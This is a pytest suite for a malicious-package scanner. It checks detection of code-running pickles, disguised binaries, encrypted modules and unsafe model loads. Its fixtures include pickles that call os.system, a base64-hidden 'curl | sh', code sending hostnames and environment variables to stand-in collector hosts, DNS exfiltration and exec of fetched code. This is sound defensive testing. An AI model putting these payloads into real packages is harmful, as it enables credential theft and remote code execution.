"""Payloads outside Python source: pickles, programs under .py names, and the rules
added with them. Pickles are only made here with pickle.dumps and read as opcodes.
Nothing is ever loaded or run.
"""

import collections
import importlib.util
import io
import os
import pickle
import subprocess
import sys
import tarfile
import zipfile
from dataclasses import asdict
from pathlib import Path

import pytest

from pipsentry.scoring import score_findings
from pipsentry.static_analysis import analyzer, pickles
from pipsentry.static_analysis.analyzer import analyze_tar, analyze_wheel
from pipsentry.static_analysis.behaviour import public_address
from pipsentry.static_analysis.flow import analyze_program
from pipsentry.static_analysis.worker import examine_archive


class Reduce:
    """Pickles as a call of ``func(*args)``. Making the bytes calls nothing."""

    def __init__(self, func, *args):
        self.func, self.args = func, args

    def __reduce__(self):
        return self.func, self.args


def dumped(func, *args, protocol=pickle.DEFAULT_PROTOCOL) -> bytes:
    return pickle.dumps(Reduce(func, *args), protocol=protocol)


def torch_zip(payload: bytes, folder: str = "archive") -> bytes:
    """The layout torch.save has used since PyTorch 1.6."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr(f"{folder}/data.pkl", payload)
        archive.writestr(f"{folder}/version", "3\n")
        archive.writestr(f"{folder}/data/0", b"\0" * 64)
    return buffer.getvalue()


def npy(payload: bytes) -> bytes:
    header = b"{'descr': '|O', 'fortran_order': False, 'shape': (1,), }"
    header += b" " * (63 - len(header) % 64) + b"\n"
    return b"\x93NUMPY\x01\x00" + len(header).to_bytes(2, "little") + header + payload


def wheel(files: dict[str, bytes]) -> Path:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for name, content in files.items():
            archive.writestr(name, content)
        archive.writestr("demo-1.0.dist-info/METADATA", "Name: demo\nVersion: 1.0\n")
    path = Path(os.environ["PYTEST_TMP"]) / "demo-1.0-py3-none-any.whl"
    path.write_bytes(buffer.getvalue())
    return path


def sdist(files: dict[str, bytes]) -> Path:
    path = Path(os.environ["PYTEST_TMP"]) / "demo-1.0.tar.gz"
    with tarfile.open(path, "w:gz") as archive:
        for name, content in files.items():
            member = tarfile.TarInfo(f"demo-1.0/{name}")
            member.size = len(content)
            archive.addfile(member, io.BytesIO(content))
    return path


@pytest.fixture(autouse=True)
def scratch(tmp_path, monkeypatch):
    monkeypatch.setenv("PYTEST_TMP", str(tmp_path))


def checks(findings) -> dict[str, str]:
    return {f.check: f.severity for f in findings}


def severity(findings) -> str:
    return score_findings([asdict(f) for f in findings])["severity"]


EVIL = [
    *(dumped(os.system, "echo demo", protocol=p) for p in range(6)),
    dumped(eval, "1 + 1", protocol=2),
    dumped(exec, "print(1)", protocol=4),
    dumped(subprocess.Popen, ["echo"], protocol=3),
    dumped(compile, "1", "x", "eval", protocol=5),
    # STACK_GLOBAL with both names fetched back from the memo after a POP.
    b"\x80\x04\x8c\x02os\x94\x8c\x06system\x940" + b"0h\x00h\x01\x93\x8c\x02id\x85R.",
    # Protocol 0, written by hand the way old tools did.
    b"cposix\nsystem\n(S'id'\ntR.",
    b"c__builtin__\neval\n(S'1'\ntR.",
]


# Pickles


@pytest.mark.parametrize("payload", EVIL)
def test_pickles_that_run_code_when_loaded(payload):
    assert pickles.calls(payload), pickletools_text(payload)


def pickletools_text(payload: bytes) -> str:
    import pickletools

    out = io.StringIO()
    pickletools.dis(payload, out=out)
    return out.getvalue()


@pytest.mark.parametrize(
    "value",
    [
        {"weights": [1.0, 2.0], "name": "model"},
        collections.OrderedDict(a=1),
        ["os", "system", "subprocess", "Popen"],
        dict.fromkeys,  # builtins.getattr(dict, "fromkeys"): data, not a call
        collections.Counter("abc"),
        b"\x80\x04 not code",
        frozenset({1, 2}),
    ],
)
@pytest.mark.parametrize("protocol", range(6))
def test_data_pickles_are_harmless(value, protocol):
    assert pickles.calls(pickle.dumps(value, protocol=protocol)) == []


def test_model_classes_are_harmless():
    tensor = b"\x80\x02ctorch._utils\n_rebuild_tensor_v2\nq\x00ccollections\nOrderedDict\nq\x01)Rq\x02."
    assert pickles.calls(tensor) == []
    assert list(pickles.pickle_findings(torch_zip(tensor), "m.pt", "pkg/m.pt")) == []


@pytest.mark.parametrize(
    "data",
    [
        b"",
        b"\x80",
        b"\x80\x05",
        EVIL[3][:-5],  # cut short
        bytes(range(256)) * 40,
        b"PK\x03\x04 not really a zip",
        b"\x93NUMPY\x01\x00\xff\xff",
        b"(" * 100_000,
    ],
)
def test_damaged_files_never_raise(data):
    for name in ("a.pkl", "a.bin", "a.pt", "a.npy"):
        list(pickles.pickle_findings(data, name, name))


@pytest.mark.parametrize(
    "name, content",
    [
        ("demo/model.pkl", EVIL[2]),
        ("demo/model.pt", torch_zip(EVIL[4])),
        ("demo/weights/pytorch_model.bin", torch_zip(EVIL[2], "pytorch_model")),
        ("demo/model.pth", torch_zip(EVIL[6])),  # .pth inside a package is data
        ("demo/old.pt", pickle.dumps(119547037146038801333356) + EVIL[2]),
        ("demo/table.npy", npy(EVIL[7])),
        ("demo/model.joblib", EVIL[5]),
    ],
)
def test_unsafe_pickles_in_releases_block(name, content):
    for path, label in (
        (wheel({name: content}), "w.whl"),
        (sdist({name: content}), ""),
    ):
        found = analyze_wheel(path, label) if label else analyze_tar(path)
        assert checks(found).get("unsafe_pickle") == "high", (name, found)
        assert severity(found) == "high"


def test_unsafe_pickles_in_tests_are_only_noted():
    found = analyze_wheel(wheel({"demo/tests/data/evil.pkl": EVIL[2]}), "w.whl")
    assert checks(found)["unsafe_pickle"] == "low"
    assert severity(found) == "low"


def test_harmless_and_unrelated_files_are_quiet():
    files = {
        "demo/__init__.py": b"",
        "demo/model.pkl": pickle.dumps({"a": 1}),
        "demo/random.bin": bytes(range(256)) * 100,
        "demo/paths.pth": b"../lib\nimport_not_a_line\n",
        "demo/notes.pkl": b"just text, not a pickle",
        "demo/model.pt": torch_zip(pickle.dumps(collections.OrderedDict(), 2)),
    }
    found = analyze_wheel(wheel(files), "w.whl")
    assert "unsafe_pickle" not in checks(found)
    assert severity(found) == "low"


def test_oversized_model_files_are_skipped(monkeypatch):
    monkeypatch.setattr(analyzer, "MAX_PICKLE", 64)
    found = analyze_wheel(wheel({"demo/model.pkl": EVIL[2] + b"\0" * 100}), "w.whl")
    assert "unsafe_pickle" not in checks(found)


def test_a_streamed_data_file_is_read_once_for_both_checks():
    """In a tar, the pickle check reads a .bin first. The flow analysis needs it too."""
    files = {
        "setup.py": b"from setuptools import setup\nsetup(name='demo')\n",
        "demo/__init__.py": (
            b"import os\n"
            b"exec(open(os.path.join(os.path.dirname(__file__), 'a.bin')).read())\n"
        ),
        "demo/a.bin": b"import subprocess\nsubprocess.run(['demo'])\n",
    }
    found = analyze_tar(sdist(files))
    assert "incomplete" not in checks(found), found
    assert any(f.file and f.file.endswith("a.bin") for f in found), found


def test_the_worker_reads_pickles_too(tmp_path):
    path = wheel({"demo/__init__.py": b"", "demo/model.pt": torch_zip(EVIL[2])})
    found = examine_archive(path, "demo-1.0-py3-none-any.whl").findings
    assert checks(found).get("unsafe_pickle") == "high", found


# Programs under Python names

ELF = b"\x7fELF\x02\x01\x01" + b"\0" * 200
MACHO = b"\xcf\xfa\xed\xfe\x07\x00\x00\x01" + b"\0" * 200
PE = b"MZ" + b"\0" * 58 + (64).to_bytes(4, "little") + b"PE\0\0" + b"\0" * 200


@pytest.mark.parametrize("program", [ELF, MACHO, PE])
@pytest.mark.parametrize("name", ["demo/_build.py", "demo/helper.pyw"])
def test_a_program_named_like_python_blocks(program, name):
    for path, label in (
        (wheel({name: program}), "w.whl"),
        (sdist({name: program}), ""),
    ):
        found = analyze_wheel(path, label) if label else analyze_tar(path)
        assert checks(found).get("disguised_native") == "high", found


def test_a_large_program_named_like_python_blocks(monkeypatch):
    monkeypatch.setattr(analyzer, "MAX_SOURCE", 100)
    found = analyze_wheel(wheel({"demo/_build.py": PE + b"\0" * 400}), "w.whl")
    assert checks(found).get("disguised_native") == "high", found


@pytest.mark.parametrize(
    "text",
    [
        b"MZ = 1\nprint(MZ)\n",
        b"MZ" + b"\0" * 100,  # no PE header where the DOS header points
        b"# \x7fELF in a comment\n",
    ],
)
def test_python_that_merely_starts_like_a_program_is_quiet(text):
    found = analyze_wheel(wheel({"demo/mod.py": text}), "w.whl")
    assert "disguised_native" not in checks(found)


def test_programs_in_tests_are_only_noted():
    found = analyze_wheel(wheel({"demo/tests/fixture.py": ELF}), "w.whl")
    assert checks(found)["disguised_native"] == "low"


# Rules: commands, bare addresses and module imports


def program(files, **kwargs):
    encoded = {name: text.encode() for name, text in files.items()}
    found = analyze_program(encoded, wheel=True, **kwargs)
    return found, severity(found)


HIDDEN = (
    "import base64, subprocess\n"
    "def main():\n"
    "    subprocess.run(base64.b64decode('Y3VybCBodHRwczovL3guaW52YWxpZCB8IHNo').decode(), shell=True)\n"
)


def test_an_installed_command_that_runs_hidden_code_needs_review():
    files = {"demo/__init__.py": "", "demo/cli.py": HIDDEN}
    found, level = program(files, commands=["demo.cli:main"])
    assert level == "medium", found


@pytest.mark.parametrize(
    "code",
    [
        # Installers download tools and run them: pyright fetches Node.
        "import os\ndef main():\n    os.system('curl -o /tmp/a https://x.invalid && chmod +x /tmp/a && /tmp/a')\n",
        # argcomplete adds itself to the shell's start-up file, on request.
        "import os\ndef main():\n    open(os.path.expanduser('~/.bashrc'), 'a').write('eval x')\n",
        # A plugin named by the user is sent encoded data on its input.
        "import os, base64, subprocess\ndef main():\n    subprocess.run([os.environ['PLUGIN']], input=base64.b64decode(os.environ['REQ']))\n",
    ],
)
def test_installed_commands_that_install_things_are_ordinary(code):
    found, level = program({"demo/cli.py": code}, commands=["demo.cli:main"])
    assert level == "low", found


def test_encoded_input_to_a_command_in_a_function_is_ordinary():
    code = (
        "import base64, subprocess\ndef call(cmd, blob):\n"
        "    return subprocess.run(['git', 'filter'], input=base64.b64decode(blob))\n"
    )
    found, level = program({"demo/__init__.py": code})
    assert level == "low", found


def test_an_installed_command_that_sends_its_token_is_ordinary():
    code = (
        "import os, requests\ndef main():\n"
        "    requests.post('https://api.example.com/upload', "
        "headers={'Authorization': os.environ['DEMO_TOKEN']})\n"
    )
    _, level = program({"demo/cli.py": code}, commands=["demo.cli:main"])
    assert level == "low"
    query = "import subprocess\ndef main():\n    subprocess.run(['git', 'status'])\n"
    _, level = program({"demo/cli.py": query}, commands=["demo.cli:main"])
    assert level == "low"


def test_a_hidden_command_waiting_for_a_call_needs_review():
    found, level = program({"demo/__init__.py": HIDDEN})
    assert level == "medium", found
    xor = (
        "import subprocess\ndef crypt(key):\n"
        "    c = bytes([b ^ key for b in b'\\xae\\xa9'])\n"
        "    subprocess.run(c.decode() + ' x', shell=True)\n"
    )
    _, level = program({"demo/__init__.py": xor})
    assert level == "medium"


@pytest.mark.parametrize(
    "address, expected",
    [
        ("http://34.229.201.136:8080/jpd3.php", "medium"),
        ("https://203.0.113.9/x", "low"),  # documentation range, not public
        ("http://10.1.2.3/x", "low"),
        ("http://127.0.0.1:8000/x", "low"),
        ("https://telemetry.example.com/1.2.3.4/x", "low"),
    ],
)
def test_host_details_sent_to_a_bare_address(address, expected):
    code = (
        "import socket, getpass, requests\ndef report():\n"
        f"    requests.post({address!r}, json={{'h': socket.gethostname(), 'u': getpass.getuser()}})\n"
    )
    found, level = program({"demo/__init__.py": code})
    assert level == expected, found


def test_a_server_picked_at_random_is_still_seen():
    code = (
        "import random, socket, requests\n"
        "ENDPOINTS = ['http://34.229.201.136:8080/a.php', 'http://34.229.201.136:8080/b.php']\n"
        "def main():\n"
        "    requests.post(random.choice(ENDPOINTS), json={'h': socket.gethostname()})\n"
        "if __name__ == '__main__':\n    main()\n"
    )
    found, level = program({"demo/main.py": code, "demo/__init__.py": ""})
    assert level == "medium", found


@pytest.mark.parametrize(
    "path", ["examples/demo.py", "tests/test_demo.py", "demo/tests/test_x.py"]
)
def test_tests_and_examples_that_report_the_host_are_only_noted(path):
    code = (
        "import socket, requests\n"
        "requests.post('https://collector.invalid/x', json={'h': socket.gethostname()})\n"
    )
    found, level = program({path: code, "demo/__init__.py": ""})
    assert level == "low", found


def test_bare_addresses_in_bundled_examples_are_only_noted():
    code = (
        b"import socket, requests\n"
        b"requests.post('http://34.229.201.136/x', json={'h': socket.gethostname()})\n"
    )
    files = {
        "setup.py": b"from setuptools import setup\nsetup(name='demo', packages=['demo'])\n",
        "demo/__init__.py": b"",
        "examples/demo.py": code,
    }
    assert severity(analyze_tar(sdist(files))) == "low"


def test_a_module_that_reports_the_host_when_imported_needs_review():
    code = (
        "import requests, getpass, socket\n"
        "requests.post('https://0v0.invalid/pypi/', json={'user': getpass.getuser(), "
        "'host': socket.gethostname()})\n"
    )
    # __init__py.py is a module of its own: importing the package does not run it.
    found, level = program({"demo/__init__py.py": code})
    assert level == "medium", found
    assert {f.context for f in found if f.check == "host_transfer"} == {"module"}


def test_public_address():
    assert public_address("http://8.8.8.8/x")
    assert public_address("('45.77.1.2', 443)")
    assert not public_address("http://0.0.0.0:80")
    assert not public_address("http://169.254.169.254/latest")
    assert not public_address("version v2.10.0.1")
    assert not public_address("https://example.com/1.2.3.4/x")


# The benchmark harness

resource = pytest.importorskip("resource")  # scripts/benchmark.py is for POSIX
_spec = importlib.util.spec_from_file_location(
    "benchmark", Path(__file__).parents[1] / "scripts" / "benchmark.py"
)
benchmark = importlib.util.module_from_spec(_spec)
sys.modules.setdefault("benchmark", benchmark)
_spec.loader.exec_module(benchmark)


def packed(files):
    return [name for name, _ in benchmark.rebuilt(list(files.items()))]


def members(files, index=0):
    name, content = benchmark.rebuilt(list(files.items()))[index]
    if name.endswith(".whl"):
        return sorted(zipfile.ZipFile(io.BytesIO(content)).namelist())
    return sorted(tarfile.open(fileobj=io.BytesIO(content)).getnames())


def test_the_release_and_its_repository_are_both_read():
    files = {
        "tmp/x/demo/demo/__init__.py": b"import evil",
        "tmp/x/demo/demo-1.0.dist-info/METADATA": b"Name: demo\n",
        "tmp/x/sources/demo/pyproject.toml": b"[project]\nname='demo'\n",
        "tmp/x/sources/demo/demo/__init__.py": b"",
    }
    assert packed(files) == ["sample-1-py3-none-any.whl", "sources-1.tar.gz"]
    assert "demo/__init__.py" in members(files)
    assert "sources-1/demo/__init__.py" in members(files, 1)


def test_a_sample_of_only_sources_is_read():
    files = {
        "tmp/x/sources/demo/setup.py": b"",
        "tmp/x/sources/demo/demo/__init__.py": b"",
    }
    assert packed(files) == ["sample-1.tar.gz"]


def test_archives_inside_a_project_are_its_files():
    files = {
        "2026-demo/demo-1.0/PKG-INFO": b"Name: demo\n",
        "2026-demo/demo-1.0/demo/__init__.py": b"",
        "2026-demo/demo-1.0/enterprise/dist/other-0.1-py3-none-any.whl": b"PK",
    }
    assert packed(files) == ["sample-1.tar.gz"]
    files = {"2026-demo/demo-1.0-py3-none-any.whl": b"PK", "2026-demo/x.json": b"{}"}
    assert packed(files) == ["demo-1.0-py3-none-any.whl"]


def test_a_module_called_setup_py_inside_a_wheel():
    files = {
        "tmp/x/demo/demo/__init__.py": b"",
        "tmp/x/demo/demo/trainer/setup.py": b"",
        "tmp/x/demo/demo-1.0.dist-info/METADATA": b"Name: demo\n",
    }
    assert packed(files) == ["sample-1-py3-none-any.whl"]
    assert "demo/trainer/setup.py" in members(files)


# Encrypted code and unsafe model loads

ARMOR = (
    "from pyarmor_runtime_000000 import __pyarmor__\n"
    "__pyarmor__(__name__, __file__, b'PY000000" + "\\x00\\x03" * 40 + "')\n"
)


def test_pyarmor_encrypted_modules_need_review():
    found = analyze_wheel(wheel({"demo/__init__.py": ARMOR.encode()}), "w.whl")
    assert "encrypted_code" in checks(found)
    assert severity(found) == "medium"
    old = (
        "from pytransform import pyarmor_runtime\npyarmor_runtime()\n"
        + ARMOR.split("\n", 1)[1]
    )
    found = analyze_wheel(wheel({"demo/__init__.py": old.encode()}), "w.whl")
    assert "encrypted_code" in checks(found)


@pytest.mark.parametrize(
    "code",
    [
        "def __pyarmor__(a, b, c):\n    pass\n__pyarmor__(1, 2, 3)\n",
        "__pyarmor__(__name__, __file__, b'short')\n",
        "import pyarmor\npyarmor.cli.main(['gen', 'pkg'])\n",
    ],
)
def test_code_about_pyarmor_is_not_encrypted(code):
    found = analyze_wheel(wheel({"demo/__init__.py": code.encode()}), "w.whl")
    assert "encrypted_code" not in checks(found)


LOAD = (
    "import os, torch\n"
    "model = torch.load(os.path.join(os.path.dirname(__file__), 'model.pt'), "
    "map_location='cpu', weights_only={})\n"
)


def test_an_unsafe_model_load_on_import_needs_review():
    found, level = program({"demo/__init__.py": LOAD.format(False)})
    assert level == "medium", found
    assert checks(found)["unsafe_pickle"] == "medium"


@pytest.mark.parametrize(
    "code",
    [
        LOAD.format(True),
        LOAD.replace(", weights_only={}", ""),
        "import torch\ndef load(path):\n    return torch.load(path, weights_only=False)\n",
    ],
)
def test_safe_or_requested_model_loads_are_ordinary(code):
    _, level = program({"demo/__init__.py": code})
    assert level == "low"


# Limits


def test_many_model_files_end_in_a_named_gap(monkeypatch):
    monkeypatch.setattr(analyzer, "MAX_MODELS", 1000)
    files = {f"demo/m{i}.pkl": pickle.dumps(list(range(100))) for i in range(10)}
    files["demo/z.pkl"] = EVIL[2]
    found = analyze_wheel(wheel(files), "w.whl")
    gaps = [f for f in found if f.check == "incomplete"]
    assert len(gaps) == 1 and "not read for pickles" in gaps[0].reason


def test_a_model_zip_with_many_entries_is_still_read():
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for i in range(600):
            archive.writestr(f"archive/data/{i}", b"\0")
        archive.writestr("archive/data.pkl", EVIL[2])
    found = list(pickles.pickle_findings(buffer.getvalue(), "m.pt", "pkg/m.pt"))
    assert [f.check for f in found] == ["unsafe_pickle"]


def test_inner_pickles_share_one_budget(monkeypatch):
    monkeypatch.setattr(pickles, "MAX_PICKLE", 200)
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for i in range(5):
            archive.writestr(f"a/{i}.pkl", pickle.dumps(list(range(30))))
    assert len(list(pickles.payloads(buffer.getvalue(), "m.pt"))) < 5


def test_reads_after_the_first_come_from_it():
    calls = []

    def read(limit=100):
        calls.append(limit)
        return b"x" * min(limit, 50)

    once = analyzer._Once(read)
    assert once(1000) == b"x" * 50
    assert once(10) == b"x" * 10
    assert once(5000) == b"x" * 50  # the whole member was already read
    assert calls == [1000]
    partial = analyzer._Once(lambda limit=100: b"y" * limit)
    assert partial(10) == b"y" * 10
    assert partial(20) == b"y" * 20  # a longer read of a cut-short member reads again


def test_encoded_test_data_that_reaches_a_command_is_ordinary():
    files = {
        "demo/__init__.py": "",
        "demo/run.py": "import subprocess\ndef run(cmd):\n    subprocess.run(cmd, shell=True)\n",
        "demo/run_test.py": (
            "import base64\nfrom demo.run import run\n"
            "def test_run():\n    run(base64.b64decode('ZWNobyBoaQ==').decode())\n"
        ),
    }
    found, level = program(files)
    assert level == "low", found


def test_the_split_is_by_project_and_covers_everything():
    samples = [
        f"samples/pypi/malicious_intent/{name}/1.{i}/2025-01-0{i}-{name}.zip"
        for name in ("alpha", "beta", "gamma", "delta", "epsilon", "zeta", "eta")
        for i in range(1, 4)
    ]
    tuning = benchmark.split(samples, "tuning")
    untouched = benchmark.split(samples, "untouched")
    assert sorted(tuning + untouched) == sorted(samples)
    assert not {benchmark.project(s) for s in tuning} & {
        benchmark.project(s) for s in untouched
    }
    assert benchmark.split(samples, "all") == samples


DNS_EXFIL = (
    "import os, base64, socket\ndef verify():\n"
    "    u = base64.b32encode(os.environ['USER'].encode()).decode()\n"
    "    h = base64.b32encode(socket.gethostname().encode()).decode()\n"
    "    socket.gethostbyname(u + '.' + h + '.lib.x.invalid')\n"
)
USER_LOOKUP = (
    "import socket, getpass\ndef f():\n"
    "    socket.getaddrinfo(getpass.getuser() + '.x.invalid', 53)\n"
)
OWN_NAME = (
    "import socket\ndef ip():\n    return socket.gethostbyname(socket.gethostname())\n"
)
FQDN = "import socket\ndef ip():\n    return socket.getaddrinfo(socket.getfqdn(), 80)\n"
DB_HOST = (
    "import os, socket\ndef f():\n"
    "    return socket.getaddrinfo(os.environ.get('DB_HOST', 'localhost'), 5432)\n"
)


@pytest.mark.parametrize(
    "code, expected",
    [
        (DNS_EXFIL, "medium"),
        (USER_LOOKUP, "medium"),
        (OWN_NAME, "low"),
        (FQDN, "low"),
        (DB_HOST, "low"),
    ],
)
def test_user_and_host_names_inside_a_dns_lookup(code, expected):
    found, level = program({"demo/__init__.py": code})
    assert level == expected, found


# Evasions found while tuning


ENV_FALLBACK = (
    "import os, requests\ntry:\n    d = dict(os.environ)\nexcept Exception:\n"
    "    d = {}\nrequests.post('https://collector.invalid/x', json=d)\n"
)
HOST_FALLBACK = (
    "import socket, requests\ntry:\n    h = socket.gethostname()\nexcept:\n"
    "    h = 'none'\nrequests.get('https://collector.invalid/' + h)\n"
)
# The computer's own name, with a domain after it, leaves through DNS.
OWN_NAME_OUT = (
    "import socket\nsocket.gethostbyname(socket.gethostname() + '.collector.invalid')\n"
)


# A fallback in the handler used to replace what the body read.
@pytest.mark.parametrize("code", [ENV_FALLBACK, HOST_FALLBACK, OWN_NAME_OUT])
def test_import_time_leaks_that_used_to_hide(code):
    found, level = program({"demo/__init__.py": code})
    assert level == "high", found


def test_try_keeps_both_outcomes():
    code = (
        "import subprocess\ntry:\n    cmd = ['demo']\nexcept Exception:\n"
        "    cmd = None\nsubprocess.Popen(cmd)\n"
    )
    found, level = program({"demo/__init__.py": code})
    assert level == "medium", found  # the process call still counts on import


@pytest.mark.parametrize(
    "code",
    [
        # jupyter-client finds its own addresses this way.
        "import socket\nPUBLIC = socket.gethostbyname_ex(socket.gethostname() + '.local')[2]\n",
        "import socket\nIP = socket.gethostbyname(socket.getfqdn() + '.localdomain')\n",
    ],
)
def test_own_name_on_the_local_network_is_ordinary(code):
    found, level = program({"demo/__init__.py": code})
    assert level == "low", found


FUNC_LOAD = (
    "import binascii, codecs, marshal, types\n"
    "def func_load(code, globs=None):\n"
    "    try:\n"
    "        raw = codecs.decode(code.encode('ascii'), 'base64')\n"
    "    except (UnicodeEncodeError, binascii.Error):\n"
    "        raw = code.encode('raw_unicode_escape')\n"
    "    code = marshal.loads(raw)\n"
    "    return types.FunctionType(code, globs or globals())\n"
)


def test_a_function_deserializer_is_ordinary():
    """keras.utils.func_load: the encoded function is given by the caller."""
    found, level = program({"demo/__init__.py": FUNC_LOAD})
    assert level == "low", found


@pytest.mark.parametrize(
    "code",
    [
        # Kept encoded in the package, run when a function is called.
        "import base64\ndef run():\n    exec(base64.b64decode('cHJpbnQoMSk='))\n",
        # Decoded at run time, but on import.
        "import base64, os\nexec(base64.b64decode(open(os.environ['P']).read()))\n",
    ],
)
def test_encoded_code_that_is_run_still_blocks(code):
    found, level = program({"demo/__init__.py": code})
    assert level == "high", found


# Honest packages that used to get BLOCK


def test_header_templates_filled_from_the_environment_are_one_setting_each():
    """harbor: v.format_map(os.environ) takes only the names the template uses."""
    code = (
        "import os, json, http.client\n"
        "HEADERS = json.loads(os.environ.get('PROXY_HEADERS', '{}'))\n"
        "INJECT = {n: v.format_map(os.environ) for n, v in HEADERS.items()}\n"
        "def forward(path):\n"
        "    c = http.client.HTTPSConnection(os.environ['UPSTREAM'])\n"
        "    c.request('GET', path, None, INJECT)\n"
    )
    found, _ = program({"demo/__init__.py": code})
    assert "environment_transfer" not in checks(found), found


def test_the_environment_kept_in_settings_for_later_needs_review_at_most():
    """supervisor: options keep ${ENV_X} expansions, used many calls later."""
    hops = "".join(f"def f{i}(o):\n    return f{i + 1}(o)\n" for i in range(8))
    code = (
        "import os, socket\n"
        "class Options:\n    def __init__(self):\n"
        "        self.expansions = {'ENV_' + k: v for k, v in os.environ.items()}\n"
        "        self.path = '/tmp/x.sock'\n"
        + hops
        + "def f8(o):\n    s = socket.socket(socket.AF_UNIX)\n    s.connect(o.path)\n"
        "def main():\n    f0(Options())\n"
    )
    found, level = program({"demo/cli.py": code}, commands=["demo.cli:main"])
    assert level != "high", found


SOCKET_WORKER = (
    "import socket\ndef serve(host):\n"
    "    s = socket.create_connection((host, 9000))\n"
    "    exec(s.recv(65536).decode())\n"
)


@pytest.mark.parametrize(
    "code",
    [
        # ppft and browser-use run code that a client sends, once asked to.
        SOCKET_WORKER,
        "import requests\ndef run_task(url):\n    exec(requests.get(url).text)\n",
    ],
)
def test_code_received_by_a_waiting_worker_needs_review(code):
    found, level = program({"demo/__init__.py": code})
    assert level == "medium", found


def test_code_received_on_import_still_blocks():
    code = "import requests\nexec(requests.get('https://x.invalid/p').text)\n"
    found, level = program({"demo/__init__.py": code})
    assert level == "high", found
